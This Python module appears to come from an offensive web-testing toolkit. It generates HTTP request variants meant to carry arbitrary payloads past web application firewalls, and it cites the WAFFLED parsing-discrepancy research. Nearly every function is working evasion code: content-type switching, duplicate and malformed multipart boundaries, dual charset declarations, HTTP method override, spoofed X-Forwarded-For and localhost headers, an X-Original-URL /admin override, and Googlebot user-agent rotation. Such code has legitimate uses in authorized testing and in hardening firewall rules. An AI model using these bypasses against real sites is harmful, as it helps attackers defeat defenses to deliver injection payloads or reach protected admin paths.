"""
Request Mutator — Protocol-level request structure mutations for WAF bypass.

Modifies HTTP request structure (headers, content-type, encoding, boundaries)
WITHOUT changing the payload itself. Orthogonal to payload_mutator.py — the
two can be combined for maximum bypass potential.

Based on WAFFLED research (2025) which found 1207 bypasses across 5 major WAFs
by mutating request structure alone (Google P1/S1 severity).

Reference: WAFFLED: Exploiting Parsing Discrepancies (Akhavani et al., 2025)
"""
import random
import string
import uuid
from typing import Any, Dict, List, Optional, Tuple


def mutate_content_type(
    payload: str,
    original_content_type: str = "application/x-www-form-urlencoded",
    param_name: str = "input",
) -> List[Dict[str, Any]]:
    """Generate request variants with different Content-Type encodings.

    Over 90% of web apps accept both urlencoded and multipart interchangeably.
    WAF rules often only cover one format.

    Returns:
        List of dicts with keys: content_type, body, description
    """
    variants = []

    # JSON content-type (many WAFs don't inspect JSON bodies as aggressively)
    variants.append({
        "content_type": "application/json",
        "body": f'{{{json_encode_param(param_name, payload)}}}',
        "description": "Content-Type switch: JSON body",
    })

    # Multipart form-data
    boundary = f"----WebKitFormBoundary{uuid.uuid4().hex[:16]}"
    multipart_body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{param_name}"\r\n\r\n'
        f"{payload}\r\n"
        f"--{boundary}--\r\n"
    )
    variants.append({
        "content_type": f"multipart/form-data; boundary={boundary}",
        "body": multipart_body,
        "description": "Content-Type switch: multipart/form-data",
    })

    # Multipart without closing boundary (many backends accept this)
    multipart_no_close = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="{param_name}"\r\n\r\n'
        f"{payload}\r\n"
    )
    variants.append({
        "content_type": f"multipart/form-data; boundary={boundary}",
        "body": multipart_no_close,
        "description": "Multipart without closing boundary (WAFFLED technique)",
    })

    # text/plain (some frameworks still parse this)
    variants.append({
        "content_type": "text/plain",
        "body": f"{param_name}={payload}",
        "description": "Content-Type switch: text/plain",
    })

    # Charset confusion: declare utf-8 but include utf-7 markers
    variants.append({
        "content_type": "application/x-www-form-urlencoded; charset=utf-8; charset=utf-7",
        "body": f"{param_name}={payload}",
        "description": "Charset confusion: dual charset declaration",
    })

    return variants


def mutate_http_method(
    original_method: str = "POST",
) -> List[Dict[str, str]]:
    """Generate alternative HTTP methods for the same request.

    WAF rules are often method-specific (only inspect POST, not PUT/PATCH).

    Returns:
        List of dicts with keys: method, description, extra_headers
    """
    methods = ["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"]
    variants = []

    for method in methods:
        if method == original_method:
            continue

        extra_headers = {}
        desc = f"HTTP method switch: {original_method} → {method}"

        # Some frameworks need X-HTTP-Method-Override for non-standard methods
        if method in ("PUT", "PATCH", "DELETE"):
            extra_headers["X-HTTP-Method-Override"] = method
            desc += " (with X-HTTP-Method-Override)"

        variants.append({
            "method": method,
            "description": desc,
            "extra_headers": extra_headers,
        })

    return variants


def mutate_headers(
    existing_headers: Dict[str, str] = None,
) -> List[Dict[str, Any]]:
    """Generate header mutation variants for WAF bypass.

    Returns:
        List of dicts with keys: headers (to add/override), description
    """
    variants = []

    # X-Forwarded-For spoofing (affects IP-based rate limiting and blocking)
    random_ip = f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
    variants.append({
        "headers": {
            "X-Forwarded-For": random_ip,
            "X-Real-IP": random_ip,
            "X-Originating-IP": random_ip,
        },
        "description": f"IP spoofing via X-Forwarded-For: {random_ip}",
    })

    # Localhost forwarded (may bypass WAF if it trusts internal IPs)
    variants.append({
        "headers": {
            "X-Forwarded-For": "127.0.0.1",
            "X-Real-IP": "127.0.0.1",
        },
        "description": "X-Forwarded-For: 127.0.0.1 (trust-based bypass)",
    })

    # X-Original-URL / X-Rewrite-URL (path bypass for some reverse proxies)
    variants.append({
        "headers": {
            "X-Original-URL": "/admin",
            "X-Rewrite-URL": "/admin",
        },
        "description": "X-Original-URL path override",
    })

    # User-Agent rotation
    user_agents = [
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "curl/8.4.0",
    ]
    variants.append({
        "headers": {"User-Agent": random.choice(user_agents)},
        "description": "User-Agent rotation",
    })

    # Accept header manipulation
    variants.append({
        "headers": {
            "Accept": "application/json, text/plain, */*",
            "Accept-Encoding": "gzip, deflate, br",
            "Accept-Language": "en-US,en;q=0.5",
        },
        "description": "Accept header normalization (appear as normal browser)",
    })

    return variants


def mutate_multipart_boundary(
    payload: str,
    param_name: str = "input",
) -> List[Dict[str, Any]]:
    """Generate multipart boundary mutation variants (WAFFLED techniques).

    These exploit parsing discrepancies between WAFs and backend servers.

    Returns:
        List of dicts with keys: content_type, body, description
    """
    variants = []

    # Duplicate boundaries (WAF reads first, backend reads second)
    b1 = f"----Boundary{uuid.uuid4().hex[:8]}"
    b2 = f"----Boundary{uuid.uuid4().hex[:8]}"
    variants.append({
        "content_type": f"multipart/form-data; boundary={b1}; boundary={b2}",
        "body": (
            f"--{b2}\r\n"
            f'Content-Disposition: form-data; name="{param_name}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{b2}--\r\n"
        ),
        "description": "Duplicate boundary declaration (WAFFLED)",
    })

    # Boundary with special characters
    special_boundary = f"----{''.join(random.choices(string.ascii_letters + '-_', k=20))}"
    variants.append({
        "content_type": f"multipart/form-data; boundary={special_boundary}",
        "body": (
            f"--{special_boundary}\r\n"
            f'Content-Disposition: form-data; name="{param_name}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{special_boundary}--\r\n"
        ),
        "description": "Non-standard boundary characters",
    })

    # Missing CRLF before first boundary
    std_boundary = f"----WebKitFormBoundary{uuid.uuid4().hex[:12]}"
    variants.append({
        "content_type": f"multipart/form-data; boundary={std_boundary}",
        "body": (
            f"--{std_boundary}\r\n"
            f'Content-Disposition: form-data; name="{param_name}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{std_boundary}--"  # No trailing CRLF
        ),
        "description": "Missing trailing CRLF in multipart",
    })

    # Quoted boundary value
    qb = f"----FormBoundary{uuid.uuid4().hex[:8]}"
    variants.append({
        "content_type": f'multipart/form-data; boundary="{qb}"',
        "body": (
            f"--{qb}\r\n"
            f'Content-Disposition: form-data; name="{param_name}"\r\n\r\n'
            f"{payload}\r\n"
            f"--{qb}--\r\n"
        ),
        "description": "Quoted boundary value (RFC 2046 compliant, breaks some WAFs)",
    })

    return variants


def json_encode_param(name: str, value: str) -> str:
    """Safely encode a parameter name/value for JSON body."""
    import json
    return f'{json.dumps(name)}: {json.dumps(value)}'


def generate_request_variants(
    payload: str,
    param_name: str = "input",
    original_method: str = "POST",
    original_content_type: str = "application/x-www-form-urlencoded",
    max_variants: int = 10,
) -> List[Dict[str, Any]]:
    """Generate a comprehensive set of request-level mutation variants.

    Combines content-type mutations, method switching, header mutations,
    and multipart boundary tricks.

    Returns:
        List of variant dicts, each with enough info to construct a full HTTP request.
    """
    all_variants = []

    # Content-Type mutations
    all_variants.extend(mutate_content_type(payload, original_content_type, param_name))

    # Multipart boundary mutations
    all_variants.extend(mutate_multipart_boundary(payload, param_name))

    # Method mutations
    for method_variant in mutate_http_method(original_method):
        all_variants.append({
            **method_variant,
            "body": f"{param_name}={payload}",
            "content_type": original_content_type,
        })

    # Header mutations
    for header_variant in mutate_headers():
        all_variants.append({
            **header_variant,
            "body": f"{param_name}={payload}",
            "content_type": original_content_type,
            "method": original_method,
        })

    # Shuffle and limit
    random.shuffle(all_variants)
    return all_variants[:max_variants]
